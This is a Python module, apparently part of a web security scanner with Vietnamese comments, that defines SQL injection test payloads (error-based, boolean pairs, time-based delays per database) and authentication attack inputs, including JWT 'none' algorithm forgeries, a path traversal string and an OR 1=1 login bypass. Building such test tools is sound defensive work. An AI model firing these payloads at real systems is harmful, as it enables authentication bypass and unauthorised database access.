"""
Security testing payloads for SQL Injection
Được tối ưu hóa: phân nhóm rõ ràng, gom cặp Boolean và phân loại sẵn DBMS cho Time-based.
"""


class SQLiPayloads:
    """
    Tập hợp các payload kiểm thử SQL Injection theo 3 kỹ thuật:
    Error-based, Boolean-based (cặp 1:1), và Time-based (phân nhóm theo DBMS)
    """

    # 1. Chữ ký lỗi của các hệ CSDL
    ERROR_SIGNATURES = {
        "mysql": [
            "sql syntax",
            "mysql_fetch",
            "mysql_num_rows",
            "warning: mysql",
            "mysqli",
            "mysql error",
            "mysql_",
        ],
        "postgres": [
            "postgresql",
            "pg_query",
            "pg_exec",
            "syntax error at or near",
            "error: syntax error",
            "pg_",
            "pgsql",
            "postgres error",
        ],
        "mssql": [
            "odbc sql server",
            "sqlserver jdbc driver",
            "msg ",
            "sqlexception",
            "microsoft sql",
            "sql server",
            "unclosed quotation mark",
        ],
        "oracle": [
            "ora-",
            "ora-01756",
            "oracle.jdbc",
            "oracle error",
            "oracle database",
            "pl/sql",
        ],
        "sqlite": [
            "sqlite3.operationalerror",
            "sqlite error",
            "near \"\": syntax error",
            "unrecognized token",
        ],
    }

    # 2. Payload Error-based (Cố tình làm vỡ cú pháp SQL để kích hoạt hiển thị lỗi)
    ERROR_BASED = [
        "'",                           # Phá vỡ chuỗi nháy đơn
        "''",                          # Kiểm tra escaping
        "\"",                          # Phá vỡ chuỗi nháy kép
        "\\",                          # Phá vỡ escape character
        "')",                          # Phá vỡ chuỗi trong ngoặc đơn
        "'))",                         # Phá vỡ chuỗi trong ngoặc kép
        "1' OR '1'='1",                # Bypass cơ bản
        "admin'--",                    # Comment chuẩn SQL
        "admin'#",                     # Comment chuẩn MySQL
    ]

    # 3. Payload Boolean-based (Được ghép sẵn thành từng CẶP tương ứng 1:1)
    BOOLEAN_PAIRS = [
        # Ngữ cảnh 1: Tham số dạng số nguyên (Numeric context, vd: ?id=1)
        {
            "name": "Numeric Context",
            "true": "1 AND 1=1",
            "false": "1 AND 1=2",
        },
        # Ngữ cảnh 2: Tham số dạng chuỗi nháy đơn (String context, vd: ?user=admin)
        {
            "name": "String Context",
            "true": "' AND '1'='1",
            "false": "' AND '1'='2",
        },
        # Ngữ cảnh 3: Tham số nằm trong dấu ngoặc (Parentheses context, vd: ?search=abc)
        {
            "name": "Parentheses Context",
            "true": "') AND ('1'='1",
            "false": "') AND ('1'='2",
        },
        # Ngữ cảnh 4: Phép nối OR (dành cho trường hợp giá trị gốc không tồn tại)
        {
            "name": "OR Context",
            "true": "' OR '1'='1",
            "false": "' OR '1'='2",
        },
    ]

    # 4. Payload Time-based (Gom nhóm sẵn theo từng DBMS, dùng thời gian delay 3 giây)
    TIME_BASED = {
        "mysql": [
            "1' AND SLEEP(3)--",
            "' OR SLEEP(3)--",
            "1; SELECT SLEEP(3)--",
        ],
        "postgres": [
            "'||pg_sleep(3)--",
            "1' AND (SELECT pg_sleep(3)) IS NOT NULL--",
            "1; SELECT pg_sleep(3)--",
        ],
        "mssql": [
            "'; WAITFOR DELAY '0:0:3'--",
            "1'; WAITFOR DELAY '0:0:3'--",
        ],
    }

    @classmethod
    def get_error_signatures(cls) -> dict[str, list[str]]:
        return cls.ERROR_SIGNATURES





class AuthPayloads:
    """
    Authentication test payloads
    """

    JWT_NONE_ALGORITHM_VARIANTS = [
        "none",
        "None",
        "NONE",
        "nOnE",
        "NoNe",
        "NOne",
    ]

    COMMON_AUTH_HEADERS = [
        "Authorization",
        "X-API-Key",
        "X-Auth-Token",
        "X-Access-Token",
        "Bearer",
        "Token",
        "API-Key",
        "ApiKey",
        "Access-Token",
        "Session",
        "X-Session-Token",
        "X-CSRF-Token",
        "Authentication",
    ]

    INVALID_TOKEN_FORMATS = [
        "",  # Empty token
        "invalid",
        "null",
        "undefined",
        "Bearer",  # Just the prefix
        "Bearer ",  # Prefix with space
        "1234567890",
        "admin",
        "../../../etc/passwd",
        "' OR '1'='1",
    ]

    JWT_ATTACKS = [
        "eyJhbGciOiJub25lIn0.eyJ1c2VyIjoiYWRtaW4ifQ.",  # None algorithm
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ",  # No signature
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.e30",  # Empty payload
    ]

    @classmethod
    def get_all_headers(cls) -> list[str]:
        """
        Get all auth header names

        Returns:
            list[str]: All authentication header variations
        """
        return cls.COMMON_AUTH_HEADERS

    @classmethod
    def get_jwt_none_variants(cls) -> list[str]:
        """
        Get JWT none algorithm case variations

        Returns:
            list[str]: None algorithm variations for testing
        """
        return cls.JWT_NONE_ALGORITHM_VARIANTS

